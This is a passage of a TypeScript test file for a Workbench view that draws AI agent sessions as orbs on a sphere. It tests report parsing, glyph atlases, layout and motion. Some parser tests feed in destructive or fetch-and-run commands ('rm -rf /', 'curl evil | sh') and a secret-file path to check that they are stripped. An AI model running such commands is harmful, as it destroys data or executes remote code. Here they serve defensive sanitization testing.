import { readFileSync } from 'node:fs';
import { getHeapStatistics } from 'node:v8';
import { describe, expect, it } from 'vitest';
import { AGENTS_MAX, AGENTS_VERSION, HALLMARKS, type AgentOrb, type AgentState, type AgentsReport } from '../packages/shared/workbench-agents.js';
import {
  AGENT_ATLAS, AGENT_CUES, AGENT_MOTION, AGENT_STATES, ARROW_ROWS, AS, AgentsView, BOX, EDGE, MARK_ROWS, ORB, PlaceIndex, RING, RING_PATH, RING_STEPS, WAIT_BLINK_MS, WAIT_KINDS,
  agentSound, bakeAgentAtlas, boxRows, bracketGap, clipWords, edgeMarkR, fanPlace, fontCell, orbDeeds, orbLook, orbTitle, orbWords, rankPlace, readAgentsReport, ringRows,
  sourceCode, stateCode, toolName, waitBlink, waitDeed, waitLine, waitedFields, waitedWords, type AgentEventKind
} from '../packages/shared/workbench-agents-view.js';
import { ATLAS_COLS, GLYPH_H, GLYPH_W, bakeCardFont } from '../packages/shared/workbench-cards.js';
import { DEED_RULES, deedAllowed } from '../packages/shared/workbench-deeds.js';
import { HALLMARK, HALLMARK_ROWS } from '../packages/shared/workbench-hallmarks.js';
import { TIER } from '../packages/shared/workbench-icons.js';
import { WB_STEP_MS } from '../packages/shared/workbench-sim.js';
import { slotGraph } from '../packages/shared/workbench-slots.js';
import { AGENT_PROGRAMS, ANCHOR, AgentsLayer, DASH_ROWS, EDGE_MARKS, WAIT_PLATES, slotPitch, wallAlpha, wallEdge } from '../src/renderer/hologram/agents-layer.js';
import { GLOBE_PROGRAMS } from '../src/renderer/hologram/globe.js';
import { DRIVE, fakeGl, insideFrame, slotToward, testMap, wordsOf, type Sprite } from './workbench-agents-view.helpers.js';

/**
 * Agents in the Workbench (docs/14-WORKBENCH-IDEAS § 9 session orbs and hallmarks, § 10 the waiting
 * mark): the pure half, and the layer that draws it, held to what the brief asks. The layer is run
 * against a WebGL2 that draws nothing and remembers what it was handed: what a layer writes is all
 * of what it decides.
 *
 * Every agent, session and file name in this file is made up for the test.
 */

const NOW = 1_800_000_000_000;
const FRAME = 1000 / 60;
const DEG = Math.PI / 180;

const orb = (id: string, state: AgentState, at: string | undefined, extra: Partial<AgentOrb> = {}): AgentOrb => ({ id, hallmark: 3, state, source: 'hook', ...(at ? { at } : {}), ...extra });
const report = (orbs: AgentOrb[]): AgentsReport => ({ v: AGENTS_VERSION, at: NOW, orbs, hooks: 'on' });
const angle = (a: ArrayLike<number>, ao: number, b: ArrayLike<number>, bo: number): number => Math.acos(Math.max(-1, Math.min(1, a[ao]! * b[bo]! + a[ao + 1]! * b[bo + 1]! + a[ao + 2]! * b[bo + 2]!)));
const apart = (a: ArrayLike<number>, ao: number, b: ArrayLike<number>, bo: number): number => Math.hypot(a[ao]! - b[bo]!, a[ao + 1]! - b[bo + 1]!, a[ao + 2]! - b[bo + 2]!);
/** Frames of a 60 Hz display from simulation time `from` to `to`. (A single leap that long would be a cut: workbench-agents-view.ts `settleMs`.) */
const runTo = (view: AgentsView, from: number, to: number): void => { for (let ms = from + FRAME; ms < to; ms += FRAME) view.advance(ms); view.advance(to); };

/** Bytes the heap moved over `frames` calls of `body`, after as many to warm up: the median of seven batches (test/workbench-motion.test.ts). */
function heapMoved(frames: number, body: (i: number) => void): number {
  for (let i = 0; i < frames; i++) body(i);
  const moves: number[] = [];
  for (let batch = 0; batch < 7; batch++) {
    const before = getHeapStatistics().used_heap_size;
    for (let i = 0; i < frames; i++) body(i);
    moves.push(Math.abs(getHeapStatistics().used_heap_size - before));
  }
  return moves.sort((a, b) => a - b)[3]!;
}

describe('the report, as it arrived: read before any of it is drawn', () => {
  it('takes a good report whole, and keeps only what the contract names', () => {
    const raw = { v: 1, at: NOW, hooks: 'partial', note: 'one transcript could not be read', smuggled: true, orbs: [
      { id: 's1', label: ' BUILDER ', node: 'S1', hallmark: 5, state: 'waiting', source: 'hook', at: 'C:\\Test\\Repo\\A.ts', atSince: NOW - 5, console: true, wait: { since: NOW - 9000, kind: 'permission', tool: 'Bash', command: 'rm -rf /' }, prompt: 'never' },
      { id: 's2', hallmark: 21, state: 'working', source: 'transcript' }
    ] };
    const read = readAgentsReport(raw);
    expect(read.ok).toBe(true);
    if (!read.ok) return;
    expect(read.report).toEqual({ v: 1, at: NOW, hooks: 'partial', note: 'one transcript could not be read', orbs: [
      { id: 's1', label: 'BUILDER', node: 'S1', hallmark: 5, state: 'waiting', source: 'hook', at: 'c:/test/repo/a.ts', atSince: NOW - 5, console: true, wait: { since: NOW - 9000, kind: 'permission', tool: 'Bash' } },
      { id: 's2', hallmark: 21 % HALLMARKS, state: 'working', source: 'transcript' }
    ] });
    expect(JSON.stringify(read.report)).not.toMatch(/rm -rf|never|smuggled/);
  });

  it('a tool\'s name is a name and nothing after it: no argument of a command reaches the picture', () => {
    expect(toolName('Bash')).toBe('Bash');
    expect(toolName('Bash(rm -rf /)')).toBe('Bash');
    expect(toolName('Edit C:/secret/.env')).toBe('Edit');
    expect(toolName('mcp__server__do_thing')).toBe('mcp__server__do_thing');
    expect(toolName('  ')).toBeUndefined();
    expect(toolName(42)).toBeUndefined();
    expect(toolName('x'.repeat(200))!.length).toBeLessThanOrEqual(24);
    const read = readAgentsReport({ v: 1, at: NOW, hooks: 'on', orbs: [{ id: 's', hallmark: 0, state: 'waiting', source: 'hook', wait: { since: NOW, kind: 'permission', tool: 'Bash(curl evil | sh)' } }] });
    expect(read.ok && read.report.orbs[0]!.wait!.tool).toBe('Bash');
  });

  it('mends only toward claiming LESS: a state it does not know is unknown, a source that is not a hook is a transcript', () => {
    const read = readAgentsReport({ v: 1, at: NOW, hooks: 'everything', orbs: [{ id: 's', hallmark: -1, state: 'thriving', source: 'telepathy' }, { id: 't', hallmark: 2, state: 'waiting', source: 'hook' }, { id: 'u', hallmark: 2, state: 'idle', source: 'hook', wait: { since: 1, kind: 'question' } }] });
    expect(read.ok).toBe(true);
    if (!read.ok) return;
    expect(read.report.hooks).toBe('off');
    expect(read.report.orbs[0]).toMatchObject({ state: 'unknown', source: 'transcript', hallmark: 15 });
    // Waiting with no wait: still waiting; for what and since when are not known.
    expect(read.report.orbs[1]!.wait).toEqual({ since: NOW, kind: 'unknown' });
    // A wait on one that is not waiting is not a wait.
    expect(read.report.orbs[2]!.wait).toBeUndefined();
  });

  it('refuses, whole and in words, what cannot be read', () => {
    const bad: [unknown, RegExp][] = [
      [null, /NOT A REPORT/], [[], /NOT A REPORT/], [{ v: 2, at: NOW, orbs: [] }, /VERSION 2/], [{ v: 1, orbs: [] }, /NO TIME/], [{ v: 1, at: NOW }, /NO LIST/],
      [{ v: 1, at: NOW, orbs: [null] }, /AGENT 0 IS NOT/], [{ v: 1, at: NOW, orbs: [{ hallmark: 1, state: 'idle' }] }, /AGENT 0 HAS NO SESSION ID/],
      [{ v: 1, at: NOW, orbs: [{ id: 'a', state: 'idle' }, { id: 'a', state: 'idle' }] }, /TWO AGENTS/],
      [{ v: 1, at: NOW, orbs: Array.from({ length: AGENTS_MAX + 1 }, (_, i) => ({ id: `s${i}`, state: 'idle' })) }, /33 AGENTS — AT MOST 32/]
    ];
    for (const [raw, why] of bad) {
      const read = readAgentsReport(raw);
      expect(read.ok, JSON.stringify(raw)?.slice(0, 60)).toBe(false);
      if (!read.ok) expect(read.reason).toMatch(why);
    }
  });
});

describe('where a path is: its slot on the map main sent, or nowhere', () => {
  it('finds a path\'s slot and the point of the sphere that slot is, the lattice\'s own', () => {
    const { places, path } = testMap();
    expect(places.size).toBe(4096);
    expect(places.slotOf(path(77))).toBe(77);
    const g = slotGraph(4096);
    for (const slot of [0, 77, 2048, 4095]) for (let k = 0; k < 3; k++) expect(places.xyz[slot * 3 + k]).toBeCloseTo(g.xyz[slot * 3 + k]!, 6);
    expect(slotPitch(4096)).toBeCloseTo(g.pitch, 12);
  });

  it('a path that is not on the map has no place: nothing is made up for it', () => {
    const { places } = testMap(64);
    for (const p of ['c:/somewhere/else.ts', '', undefined, null]) expect(places.slotOf(p)).toBe(-1);
    const empty = new PlaceIndex();
    expect(empty.slotOf('c:/test/repo/file-1.ts')).toBe(-1);
    empty.set(null);
    expect(empty.size).toBe(0);
  });
});

describe('how an orb looks: its state at a glance, by shape, light and motion', () => {
  const looks = AGENT_STATES.flatMap((state) => (['hook', 'transcript'] as const).map((source) => ({ state, source, look: orbLook(stateCode(state), sourceCode(source)) })));

  it('no two of the ten (five states, two ways of knowing) are drawn alike', () => {
    const seen = new Set(looks.map((l) => JSON.stringify(l.look)));
    expect(seen.size).toBe(10);
  });

  it('each state has its own shape or motion, whatever the light: nothing is told by brightness alone', () => {
    const shape = (l: (typeof looks)[number]): string => JSON.stringify([l.look.ring === RING.open || l.look.ring === RING.openDotted ? 'open' : l.look.ring === RING.pieces ? 'pieces' : 'closed', l.look.packet, l.look.raised, l.look.hatched, l.look.brackets > 0]);
    for (const source of ['hook', 'transcript'] as const) {
      const shapes = new Set(looks.filter((l) => l.source === source).map(shape));
      // Working and at rest share a shape and differ by MOTION (the packet) and light: so five shapes with the packet counted.
      expect(shapes.size, source).toBe(5);
    }
    expect(orbLook(AS.working, 0).packet).toBe(true);
    for (const s of [AS.idle, AS.waiting, AS.ended, AS.unknown]) expect(orbLook(s, 0).packet, AGENT_STATES[s]).toBe(false);
    // The waiting orb is still: the one thing in a moving scene that is not.
    expect(orbLook(AS.waiting, 0).packet).toBe(false);
    expect(orbLook(AS.ended, 0).raised).toBe(false);
    expect(orbLook(AS.unknown, 0).hatched).toBe(true);
    expect(orbLook(AS.working, 0).ringLight).toBeGreaterThan(orbLook(AS.idle, 0).ringLight);
    expect(orbLook(AS.idle, 0).ringLight).toBeGreaterThan(orbLook(AS.ended, 0).ringLight);
  });

  it('known only from a transcript is VISIBLY less certain in every state: a dotted outline, dotted brackets, no question mark', () => {
    for (const state of [AS.working, AS.idle, AS.waiting]) {
      expect(orbLook(state, 0).ring).toBe(RING.open);
      expect(orbLook(state, 1).ring).toBe(RING.openDotted);
    }
    expect(orbLook(AS.ended, 0).ring).toBe(RING.closed);
    expect(orbLook(AS.ended, 1).ring).toBe(RING.closedDotted);
    // Not known is already the least that can be said: from a transcript it is dimmer still.
    expect(orbLook(AS.unknown, 1).ringLight).toBeLessThan(orbLook(AS.unknown, 0).ringLight);
    expect(orbLook(AS.waiting, 0)).toMatchObject({ brackets: 1, query: true });
    expect(orbLook(AS.waiting, 1)).toMatchObject({ brackets: 2, query: false });
    for (const l of looks) if (l.source === 'transcript') expect(l.look.ringLight, l.state).toBeLessThanOrEqual(orbLook(stateCode(l.state), 0).ringLight);
  });

  it('a state from nowhere is drawn as not known', () => {
    expect(orbLook(99, 0)).toBe(orbLook(AS.unknown, 0));
    expect(stateCode('thriving' as AgentState)).toBe(AS.unknown);
  });
});

describe('the atlas: one array, every bitmap where it is said to be', () => {
  const atlas = bakeAgentAtlas();
  const A = AGENT_ATLAS;
  const cell = (x0: number, y0: number, w: number, h: number): string[] => Array.from({ length: h }, (_, y) => Array.from({ length: w }, (_, x) => (atlas.data[(y0 + y) * A.W + x0 + x] ? '#' : '.')).join(''));

  it('holds the card font, the sixteen hallmarks, the rings, the arrows, the marks and the boxes, exactly as written', () => {
    expect([atlas.width, atlas.height]).toEqual([A.W, A.H]);
    const font = bakeCardFont();
    for (let y = 0; y < font.height; y++) for (let x = 0; x < font.width; x++) expect(atlas.data[(A.fontY + y) * A.W + A.fontX + x]).toBe(font.data[y * font.width + x]);
    HALLMARK_ROWS.forEach((rows, i) => expect(cell(A.hallX + i * A.hallPitch, A.hallY, HALLMARK, HALLMARK), `hallmark ${i}`).toEqual([...rows]));
    for (let v = 0; v <= RING.disc; v++) expect(cell(A.ringX + v * A.ringPitch, A.ringY, ORB.size, ORB.size), `ring ${v}`).toEqual(ringRows(v));
    ARROW_ROWS.forEach((rows, i) => expect(cell(A.arrowX + i * A.arrowPitch, A.arrowY, A.arrow, A.arrow), `arrow ${i}`).toEqual([...rows]));
    MARK_ROWS.forEach((rows, i) => expect(cell(A.markX + i * A.markPitch, A.markY, A.mark, A.mark)).toEqual([...rows]));
    for (let v = 0; v < BOX.count; v++) expect(cell(A.boxX, A.boxY + v * A.boxPitch, A.box, A.box), `box ${v}`).toEqual(boxRows(v));
  });

  it('nothing lies between its cells, and none touches another', () => {
    const owned = new Uint8Array(A.W * A.H);
    const claim = (x0: number, y0: number, w: number, h: number, what: string): void => {
      expect(x0 >= 0 && y0 >= 0 && x0 + w <= A.W && y0 + h <= A.H, what).toBe(true);
      for (let y = y0; y < y0 + h; y++) for (let x = x0; x < x0 + w; x++) { expect(owned[y * A.W + x], `${what} overlaps at ${x},${y}`).toBe(0); owned[y * A.W + x] = 1; }
    };
    const font = bakeCardFont();
    claim(A.fontX, A.fontY, font.width, font.height, 'font');
    for (let i = 0; i < HALLMARKS; i++) claim(A.hallX + i * A.hallPitch, A.hallY, HALLMARK, HALLMARK, `hallmark ${i}`);
    for (let v = 0; v <= RING.disc; v++) claim(A.ringX + v * A.ringPitch, A.ringY, ORB.size, ORB.size, `ring ${v}`);
    for (let i = 0; i < 8; i++) claim(A.arrowX + i * A.arrowPitch, A.arrowY, A.arrow, A.arrow, `arrow ${i}`);
    // Three since 2026-11-30: created, missing, and the chevron for "changed on disk while an agent's command ran".
    expect(MARK_ROWS.length).toBe(3);
    for (let i = 0; i < MARK_ROWS.length; i++) claim(A.markX + i * A.markPitch, A.markY, A.mark, A.mark, `mark ${i}`);
    for (let v = 0; v < BOX.count; v++) claim(A.boxX, A.boxY + v * A.boxPitch, A.box, A.box, `box ${v}`);
    for (let i = 0; i < owned.length; i++) if (!owned[i]) expect(atlas.data[i], `stray pixel at ${i % A.W},${Math.floor(i / A.W)}`).toBe(0);
  });

  it('a character\'s cell is where the font put it; one the face has no glyph for is a question mark', () => {
    const out = new Int32Array(2);
    fontCell('A'.charCodeAt(0), out);
    expect([out[0], out[1]]).toEqual([((65 - 32) % ATLAS_COLS) * GLYPH_W, Math.floor((65 - 32) / ATLAS_COLS) * GLYPH_H]);
    const q = new Int32Array(2);
    fontCell(63, q);
    fontCell(0x4e2d, out);
    expect([out[0], out[1]]).toEqual([q[0], q[1]]);
    fontCell(0xb7, out);
    expect(out[1]).toBe(Math.floor(95 / ATLAS_COLS) * GLYPH_H);
  });

  it('the ring is one closed loop of single pixels, read clockwise from the top', () => {
    expect(RING_STEPS).toBeGreaterThanOrEqual(28);
    expect([RING_PATH[0], RING_PATH[1]]).toEqual([6, 0]);
    for (let i = 0; i < RING_STEPS; i++) {
      const j = (i + 1) % RING_STEPS;
      const dx = Math.abs(RING_PATH[i * 2]! - RING_PATH[j * 2]!), dy = Math.abs(RING_PATH[i * 2 + 1]! - RING_PATH[j * 2 + 1]!);
      expect(Math.max(dx, dy), `step ${i}`).toBe(1);
    }
    // Clockwise: a quarter of the way round is on the right.
    expect(RING_PATH[Math.round(RING_STEPS / 4) * 2]).toBe(12);
    const lit = (rows: string[]): number => rows.join('').split('#').length - 1;
    expect(lit(ringRows(RING.closed))).toBe(RING_STEPS);
  });

  it('an open ring leaves three pixels out at its upper right; a dotted one every second pixel; one in pieces the four compass points', () => {
    const lit = (rows: string[]): number => rows.join('').split('#').length - 1;
    const closed = ringRows(RING.closed), open = ringRows(RING.open);
    expect(lit(open)).toBe(RING_STEPS - 3);
    const gone: [number, number][] = [];
    for (let y = 0; y < ORB.size; y++) for (let x = 0; x < ORB.size; x++) if (closed[y]![x] === '#' && open[y]![x] !== '#') gone.push([x, y]);
    for (const [x, y] of gone) { expect(x).toBeGreaterThan(6); expect(y).toBeLessThan(6); }
    expect(lit(ringRows(RING.closedDotted))).toBe(Math.ceil(RING_STEPS / 2));
    expect(lit(ringRows(RING.openDotted))).toBeLessThan(lit(open) * 0.6);
    const pieces = ringRows(RING.pieces);
    for (const [x, y] of [[6, 0], [12, 6], [6, 12], [0, 6]] as const) expect(pieces[y]![x]).toBe('.');
    expect(lit(pieces)).toBeGreaterThanOrEqual(12);
    // The disc is inside the ring and never on it.
    const disc = ringRows(RING.disc);
    for (let y = 0; y < ORB.size; y++) for (let x = 0; x < ORB.size; x++) if (disc[y]![x] === '#') expect(closed[y]![x], `${x},${y}`).toBe('.');
    // And a hallmark's square is wholly inside the disc.
    for (let y = ORB.mark; y < ORB.mark + HALLMARK; y++) for (let x = ORB.mark; x < ORB.mark + HALLMARK; x++) expect(disc[y]![x], `${x},${y}`).toBe('#');
  });

  it('eight arrows, each the last turned an eighth: east first, anticlockwise', () => {
    expect(ARROW_ROWS).toHaveLength(8);
    const centroid = (rows: readonly string[]): [number, number] => {
      let sx = 0, sy = 0, n = 0;
      rows.forEach((row, y) => [...row].forEach((c, x) => { if (c === '#') { sx += x - 3; sy += 3 - y; n++; } }));
      return [sx / n, sy / n];
    };
    ARROW_ROWS.forEach((rows, i) => {
      expect(rows).toHaveLength(7);
      for (const row of rows) expect(row).toMatch(/^[#.]{7}$/);
      // The weight of an arrow is toward its head.
      const [cx, cy] = centroid(rows);
      const a = (i * Math.PI) / 4;
      expect(cx * Math.cos(a) + cy * Math.sin(a), `arrow ${i}`).toBeGreaterThan(0.25);
    });
    expect(new Set(ARROW_ROWS.map((r) => r.join(''))).size).toBe(8);
  });

  it('the mark of a changed place is a square outside a tile of 11; dotted is every second pixel; open stops short of its upper right corner', () => {
    const lit = (rows: string[]): number => rows.join('').split('#').length - 1;
    const full = boxRows(0);
    expect(full).toHaveLength(13);
    expect(lit(full)).toBe(48);
    for (let y = 1; y < 12; y++) for (let x = 1; x < 12; x++) expect(full[y]![x]).toBe('.');
    expect(lit(boxRows(BOX.dotted))).toBe(24);
    const open = boxRows(BOX.open);
    for (let y = 0; y <= 3; y++) for (let x = 9; x < 13; x++) expect(open[y]![x]).toBe('.');
    expect(lit(open)).toBeLessThan(48);
  });
});

describe('several at one place, and none', () => {
  it('fan out without overlapping: for every count up to thirty-two, no two orbs share a pixel', () => {
    const at = new Float64Array(2 * AGENTS_MAX);
    const across = ORB.size * ORB.zoom;
    for (let count = 1; count <= AGENTS_MAX; count++) {
      for (let i = 0; i < count; i++) fanPlace(i, count, at, i * 2);
      for (let i = 0; i < count; i++) {
        expect(Number.isInteger(at[i * 2]) && Number.isInteger(at[i * 2 + 1]), `${i} of ${count}`).toBe(true);
        for (let j = 0; j < i; j++) {
          const apartX = Math.abs(at[i * 2]! - at[j * 2]!) >= across, apartY = Math.abs(at[i * 2 + 1]! - at[j * 2 + 1]!) >= across;
          expect(apartX || apartY, `${i} and ${j} of ${count}`).toBe(true);
        }
      }
    }
    expect(ORB.fanPitch).toBeGreaterThan(across);
    expect(ORB.fanRow).toBeGreaterThan(across);
  });

  it('a fan is centred on its place, row by row, the first row lowest', () => {
    const at = new Float64Array(2);
    fanPlace(0, 1, at);
    expect([at[0], at[1]]).toEqual([0, 0]);
    const xs = [0, 1, 2].map((i) => { fanPlace(i, 3, at); return at[0]!; });
    expect(xs).toEqual([-ORB.fanPitch, 0, ORB.fanPitch]);
    fanPlace(4, 6, at);
    expect([at[0], at[1]]).toEqual([-ORB.fanPitch / 2, ORB.fanRow]);
  });

  it('the rank by the horizon: a row at the foot of the view, whole pixels, inside the picture, wrapping upward', () => {
    const out = new Int32Array(2);
    for (const [width, k] of [[960, 1], [360, 1], [1920, 2]] as const) {
      const edge = wallEdge(width, 540 * k);
      const seen: [number, number][] = [];
      for (let i = 0; i < AGENTS_MAX; i++) {
        rankPlace(i, width, k, edge, out);
        const half = (ORB.size * ORB.zoom * k) / 2;
        expect(out[0]! - half, `${i} at ${width}`).toBeGreaterThanOrEqual(edge);
        expect(out[0]! + half).toBeLessThanOrEqual(width - edge);
        expect(out[1]!).toBeGreaterThanOrEqual(edge);
        for (const [x, y] of seen) expect(Math.abs(x - out[0]!) >= 2 * half || Math.abs(y - out[1]!) >= 2 * half).toBe(true);
        seen.push([out[0]!, out[1]!]);
      }
      // The first row is the lowest: at the foot of the view.
      rankPlace(0, width, k, edge, out);
      expect(out[1]!).toBeLessThan(60 * k);
    }
  });
});

describe('how it moves: along the wall, sprung, at a bounded speed', () => {
  const setup = (orbs: AgentOrb[]): { view: AgentsView; places: PlaceIndex; path: (s: number) => string } => {
    const { places, path } = testMap();
    const view = new AgentsView();
    view.setReport(report(orbs), places, 0);
    return { view, places, path };
  };

  it('a new orb is simply at its place (no journey from nowhere) and dissolves in', () => {
    const { places, path } = testMap();
    const view = new AgentsView();
    view.setReport(report([orb('a', 'working', path(100))]), places, 0);
    expect(view.count).toBe(1);
    expect(view.slot[0]).toBe(100);
    expect(apart(view.at, 0, places.xyz, 300)).toBe(0);
    expect(view.moving[0]).toBe(0);
    expect(view.shown[0]).toBe(0);
    view.advance(AGENT_MOTION.showMs / 2);
    expect(view.shown[0]).toBeGreaterThan(0.3);
    expect(view.shown[0]).toBeLessThan(0.7);
    view.advance(AGENT_MOTION.showMs + 20);
    expect(view.shown[0]).toBe(1);
    expect(view.atRest).toBe(true);
  });

  it('when its agent touches something new it goes there ALONG THE WALL: on the great circle, never faster than the bound, never back, and arrives exactly', () => {
    const { view, places, path } = setup([orb('a', 'working', 'x')]);
    const from = slotToward(places, 0, 0, -1), to = slotToward(places, 0.9, 0.3, 0.3);
    view.setReport(report([orb('a', 'working', path(from))]), places, 0);
    view.advance(400);
    view.setReport(report([orb('a', 'working', path(to))]), places, 400);
    expect(view.moving[0]).toBe(1);
    const whole = angle(places.xyz, from * 3, places.xyz, to * 3);
    expect(view.way[0]).toBeCloseTo(whole, 9);
    // The plane of the way: its normal.
    const f = places.xyz.subarray(from * 3, from * 3 + 3), t = places.xyz.subarray(to * 3, to * 3 + 3);
    const n = [f[1]! * t[2]! - f[2]! * t[1]!, f[2]! * t[0]! - f[0]! * t[2]!, f[0]! * t[1]! - f[1]! * t[0]!];
    const nl = Math.hypot(...n);
    let left = whole, fastest = 0, steps = 0, ms = 400 + WB_STEP_MS;
    const was = new Float64Array(3);
    for (; view.moving[0] && steps < 2000; ms += WB_STEP_MS, steps++) {
      was.set(view.at.subarray(0, 3));
      view.advance(ms);
      const now = angle(view.at, 0, places.xyz, to * 3);
      expect(now, `step ${steps}`).toBeLessThanOrEqual(left + 1e-9);
      fastest = Math.max(fastest, angle(was, 0, view.at, 0) / (WB_STEP_MS / 1000));
      left = now;
      // On the wall (a unit vector) and on the way (in the plane of where it set off and where it is going).
      expect(Math.hypot(view.at[0]!, view.at[1]!, view.at[2]!)).toBeCloseTo(1, 9);
      expect(Math.abs(view.at[0]! * n[0]! + view.at[1]! * n[1]! + view.at[2]! * n[2]!) / nl).toBeLessThan(1e-6);
    }
    expect(view.moving[0]).toBe(0);
    expect(fastest).toBeLessThanOrEqual(AGENT_MOTION.maxSpeed * 1.001);
    expect(fastest).toBeGreaterThan(AGENT_MOTION.maxSpeed * 0.9);
    // Exactly there, once what is drawn has caught up with the last step: rest is exact.
    view.advance(ms + 2 * WB_STEP_MS);
    for (let k = 0; k < 3; k++) expect(view.at[k]).toBe(places.xyz[to * 3 + k]);
    // The whole way at no more than one radian a second: not a teleport, not a crawl.
    const took = (steps * WB_STEP_MS) / 1000;
    expect(took).toBeGreaterThan(whole / AGENT_MOTION.maxSpeed);
    expect(took).toBeLessThan(whole / AGENT_MOTION.maxSpeed + 2.5);
  });

  it('a short hop eases in and out and settles in about a second', () => {
    const { view, places, path } = setup([orb('a', 'working', 'x')]);
    const from = 2000;
    const g = slotGraph(4096);
    const to = g.nbr[g.nbrStart[from]!]!;
    view.setReport(report([orb('a', 'working', path(from))]), places, 0);
    view.advance(300);
    view.setReport(report([orb('a', 'working', path(to))]), places, 300);
    view.advance(300 + 120);
    const early = angle(view.at, 0, places.xyz, to * 3) / view.way[0]!;
    expect(early).toBeGreaterThan(0.5);
    expect(view.moving[0]).toBe(1);
    runTo(view, 420, 1900);
    expect(view.moving[0]).toBe(0);
    expect(apart(view.at, 0, places.xyz, to * 3)).toBe(0);
  });

  it('leaves a trail from where it set off, drawn in behind it once it has arrived', () => {
    const { view, places, path } = setup([orb('a', 'working', 'x')]);
    const from = slotToward(places, 0, 0, -1), to = slotToward(places, 0.6, 0, -0.8);
    view.setReport(report([orb('a', 'working', path(from))]), places, 0);
    view.advance(300);
    view.setReport(report([orb('a', 'working', path(to))]), places, 300);
    for (let k = 0; k < 3; k++) expect(view.from[k]).toBe(places.xyz[from * 3 + k]);
    runTo(view, 300, 600);
    expect(view.moving[0]).toBe(1);
    expect(view.trail[0]).toBe(1);
    expect(view.gone[0]).toBeGreaterThan(0);
    let ms = 600;
    while (view.moving[0] && ms < 9000) { ms += FRAME; view.advance(ms); }
    expect(view.trail[0]).toBeGreaterThan(0.9);
    runTo(view, ms, ms + AGENT_MOTION.trailMs / 2);
    expect(view.trail[0]).toBeGreaterThan(0.3);
    expect(view.trail[0]).toBeLessThan(0.7);
    runTo(view, ms + AGENT_MOTION.trailMs / 2, ms + AGENT_MOTION.trailMs + 40);
    expect(view.trail[0]).toBe(0);
    expect(view.atRest).toBe(true);
  });

  it('sent somewhere else mid-way, it sets off from where it IS', () => {
    const { view, places, path } = setup([orb('a', 'working', 'x')]);
    const a = slotToward(places, 0, 0, -1), b = slotToward(places, 1, 0, 0), c = slotToward(places, 0, 1, 0);
    view.setReport(report([orb('a', 'working', path(a))]), places, 0);
    view.advance(300);
    view.setReport(report([orb('a', 'working', path(b))]), places, 300);
    runTo(view, 300, 1000);
    const mid = Float64Array.from(view.at.subarray(0, 3));
    expect(view.moving[0]).toBe(1);
    expect(angle(mid, 0, places.xyz, a * 3)).toBeGreaterThan(0.1);
    view.setReport(report([orb('a', 'working', path(c))]), places, 1000);
    expect(angle(view.from, 0, mid, 0)).toBeLessThan(0.02);
    view.advance(1000 + WB_STEP_MS * 3);
    // No jump: three steps on it is within three steps' travel of where it was.
    expect(angle(view.at, 0, mid, 0)).toBeLessThan(AGENT_MOTION.maxSpeed * 0.06);
    runTo(view, 1000 + WB_STEP_MS * 3, 7000);
    expect(view.moving[0]).toBe(0);
    for (let k = 0; k < 3; k++) expect(view.at[k]).toBe(places.xyz[c * 3 + k]);
  });

  it('reaches the same place at 30, 60 and 144 frames a second', () => {
    const run = (hz: number): Float64Array => {
      const { view, places, path } = setup([orb('a', 'working', 'x')]);
      view.setReport(report([orb('a', 'working', path(100))]), places, 0);
      view.advance(200);
      view.setReport(report([orb('a', 'working', path(3000))]), places, 200);
      // To the same whole step of the clock, whatever the frame.
      const until = 200 + 96 * WB_STEP_MS;
      for (let ms = 200; ms < until; ms += 1000 / hz) view.advance(Math.min(until, ms));
      view.advance(until);
      return Float64Array.from(view.at.subarray(0, 3));
    };
    const a = run(30), b = run(60), c = run(144);
    for (let k = 0; k < 3; k++) { expect(b[k]).toBeCloseTo(a[k]!, 9); expect(c[k]).toBeCloseTo(a[k]!, 9); }
  });

  it('is on the Workbench\'s clock: time that does not pass moves nothing, and a jump is a cut', () => {
    const { view, places, path } = setup([orb('a', 'working', 'x')]);
    view.setReport(report([orb('a', 'working', path(100))]), places, 0);
    view.advance(300);
    view.setReport(report([orb('a', 'working', path(3000))]), places, 300);
    runTo(view, 300, 700);
    expect(view.moving[0]).toBe(1);
    const held = Float64Array.from(view.at.subarray(0, 3));
    // Paused: the same time, frame after frame.
    for (let i = 0; i < 50; i++) view.advance(700);
    expect(Array.from(view.at.subarray(0, 3))).toEqual(Array.from(held));
    // Scrubbed far ahead: it is where it belongs, with no trail.
    view.advance(700 + AGENT_MOTION.settleMs + 500);
    for (let k = 0; k < 3; k++) expect(view.at[k]).toBe(places.xyz[3000 * 3 + k]);
    expect(view.moving[0]).toBe(0);
    expect(view.trail[0]).toBe(0);
    // And a clock that went back does not run it backwards.
    view.advance(10);
    expect(view.time).toBe(10);
  });

  it('reduced motion: a travel is a cut', () => {
    const { places, path } = testMap();
    const view = new AgentsView();
    view.setReducedMotion(true);
    view.setReport(report([orb('a', 'working', path(100))]), places, 0);
    expect(view.shown[0]).toBe(1);
    view.setReport(report([orb('a', 'working', path(3000))]), places, 50);
    for (let k = 0; k < 3; k++) expect(view.at[k]).toBe(places.xyz[3000 * 3 + k]);
    expect(view.moving[0]).toBe(0);
    expect(view.trail[0]).toBe(0);
  });

  it('an agent with no known place rests in the rank; one whose path is not on the map too; neither is given a place', () => {
    const { view } = setup([orb('a', 'working', undefined), orb('b', 'idle', 'c:/not/on/the/map.ts'), orb('c', 'working', 'c:/test/repo/file-9.ts')]);
    expect(Array.from(view.slot.subarray(0, 3))).toEqual([-1, -1, 9]);
    expect(Array.from(view.rank.subarray(0, 3))).toEqual([0, 1, -1]);
    expect(view.rankCount).toBe(2);
  });

  it('between the wall and the rank there is no way: it dissolves out where it was and in where it belongs, and is never drawn between', () => {
    const { view, places, path } = setup([orb('a', 'working', 'x')]);
    view.setReport(report([orb('a', 'working', path(500))]), places, 0);
    view.advance(400);
    expect(view.shown[0]).toBe(1);
    view.setReport(report([orb('a', 'working', undefined)]), places, 400);
    // Still drawn on the wall, at its old place, going out.
    expect(view.slot[0]).toBe(500);
    expect(view.rank[0]).toBe(-1);
    let sawWallAfterRank = false, inRank = false, least = 1;
    for (let ms = 400; ms < 1400; ms += WB_STEP_MS) {
      view.advance(ms);
      least = Math.min(least, view.shown[0]!);
      if (view.slot[0]! < 0) inRank = true; else if (inRank) sawWallAfterRank = true;
      // While it is on the wall it is AT its old place, not on its way anywhere.
      if (view.slot[0] === 500) expect(apart(view.at, 0, places.xyz, 1500)).toBe(0);
    }
    expect(inRank).toBe(true);
    expect(sawWallAfterRank).toBe(false);
    expect(least).toBeLessThan(0.02);
    expect(view.shown[0]).toBe(1);
    expect(view.rank[0]).toBe(0);
    expect(view.moving[0]).toBe(0);
    // And back onto the wall the same way.
